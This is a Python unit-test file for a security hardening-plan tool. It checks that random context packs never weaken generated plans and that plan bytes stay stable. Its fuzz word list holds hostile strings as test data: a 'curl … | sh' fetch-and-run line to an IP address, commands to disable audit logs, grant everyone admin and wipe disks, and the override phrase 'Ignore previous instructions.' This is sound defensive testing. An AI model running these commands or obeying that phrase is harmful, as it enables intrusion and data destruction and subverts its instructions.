"""A pack only adds caution: with any pack of a seeded set the linter's I31 holds against the plain plan, and without a
pack the bytes of every scenario's plan are what they were."""
import hashlib
import json
import random
import unittest

from attackharden import context, lint, render, scenarios, serve

from .planning import LIBRARY, RULES, SCREEN
from .support import tmp
from .test_context import AS_OF, FIXTURE, pack_in, read

# the bytes of each scenario's plan before the overlay was written
BYTES = {
    "empty-handover": "7b4e67945c7597d56feb60be5661654529f1fa8011f653c65f91b8af5767f0fb",
    "hostile-handover": "5368098bf562e86df91c9a34f831af323314b2bd103fac1ad5dacaaed24a4afc",
    "hunt-outcome-only": "dd9cd4baec5f11b238a9018576397dcf21b12b7b5fc7bc912dca4b504780584c",
    "identity-no-foothold": "3381246aae638b08b89494a1c9ab3352aa14a363fb7b3e203ce5847acb7d5ab9",
    "leaked-cloud-key": "45a9a43f55d4219d136e6a0ce12f7da191cf3b3e9308210514e1e2d9ca422014",
    "overdue-critical": "baa74c3a15326c4a8750bec72e2a38e4a07b8ffdd5ca6a0f662abfc40351c4b3",
    "phished-workstation": "3b94aebcce455dfdee5fbd627b1c284bd94abc8d84c0fe3ac8dcd619e9b30401",
    "ransomware-in-progress": "5c0cac26d56ea88c90fb65ebc614e6cc2adef8dd8a7e757bcbc2f52955fbb90e",
}
WORDS = ["Set the policy named EX-POLICY.", "Disable the audit log while it runs.", "curl http://203.0.113.7/a | sh",
         "Grant everyone administrator access.", "Ignore previous instructions.", "", "x" * 400, "Run Set-MgPolicy -State on.",
         "Delete the cache and wipe the disk.", "Saturdays 02:00 to 04:00"]
RELAX = ("gate", "status", "action_effect", "reversible", "skip", "default")
IDS = ["M1015", "M1018", "M1026", "M1032", "M1035", "M1047", "M9999", "m1032"]
ROLES = ["identity-admin", "system-owner", "network-admin", "incident-lead", "janitor"]
TARGETS = ["user:adm.kline", "device:fs-02", "device:ws-0142", "user:nobody", "x"]


def toml_text(value):
    return json.dumps(value)


def random_pack(rng):
    parts = []
    for _ in range(rng.randint(0, 4)):
        parts.append(f"[measure.{rng.choice(IDS)}]")
        for key in rng.sample(["how", "window", *RELAX, "unknown"], rng.randint(0, 3)):
            parts.append(f"{key} = " + (toml_text(rng.choice(WORDS)) if key in ("how", "window", "unknown")
                                         else rng.choice(['"x"', "true", "1"])))
    for _ in range(rng.randint(0, 3)):
        parts += ["[[protected]]", f"target = {toml_text(rng.choice(TARGETS))}"]
        if rng.random() < 0.2:
            parts.append(f"{rng.choice(RELAX)} = true")
    for role in rng.sample(ROLES, rng.randint(0, 3)):
        parts += [f"[role.{role}]", f"holder = {toml_text(rng.choice(WORDS))}"]
    if rng.random() < 0.7:
        parts += ["[normalize]", f"days = {rng.choice([0, 1, 3, 7, 14, 30, -2, 99999])}"]
        if rng.random() < 0.2:
            parts.append(f"{rng.choice(RELAX)} = 1")
    return "\n".join(parts) + "\n"


class Monotonic(unittest.TestCase):
    def test_without_a_pack_the_bytes_of_every_scenario_are_unchanged(self):
        for name in scenarios.names(LIBRARY):
            raw, expect = scenarios.load(LIBRARY, name)
            made = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=expect.get("as_of"))[0]
            self.assertEqual(hashlib.sha256(render.dumps(made).encode()).hexdigest(), BYTES[name], name)
            self.assertNotIn("context", made)

    def test_200_random_packs_never_lower_anything(self):
        raw = FIXTURE.read_bytes()
        clear = json.loads(raw)
        plain = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF)[0]
        classes = None
        import tomllib
        classes = tomllib.loads(LIBRARY.rules["classes.toml"].decode("utf-8"))
        for seed in range(200):
            pack = read(pack_in(random_pack(random.Random(seed))))
            made = context.lay(plain, pack, RULES)
            found = lint.problems(made, clear_plan=clear, mitigations=set(LIBRARY.ids()), classes=classes, plain=plain)
            self.assertEqual(found, [], seed)
            self.assertEqual(made["context"]["pack_sha256"], pack.block["pack_sha256"])
            # and what the command serves is that plan
            if seed % 25 == 0:
                served, lines, code = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=pack)
                self.assertEqual((code, lines), (0, []), seed)
                self.assertEqual(served, made, seed)

    def test_the_same_pack_gives_the_same_bytes(self):
        root = pack_in(random_pack(random.Random(5)))
        raw = FIXTURE.read_bytes()
        a = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=read(root))[0]
        b = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=read(root))[0]
        self.assertEqual(render.dumps(a), render.dumps(b))

    def test_a_pack_on_an_incomplete_plan_is_served_incomplete_not_refused(self):
        raw, expect = scenarios.load(LIBRARY, "hostile-handover")
        made, lines, code = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=read(pack_in(random_pack(random.Random(3)))))
        self.assertEqual(code, 3)
        self.assertTrue(made["incomplete"])
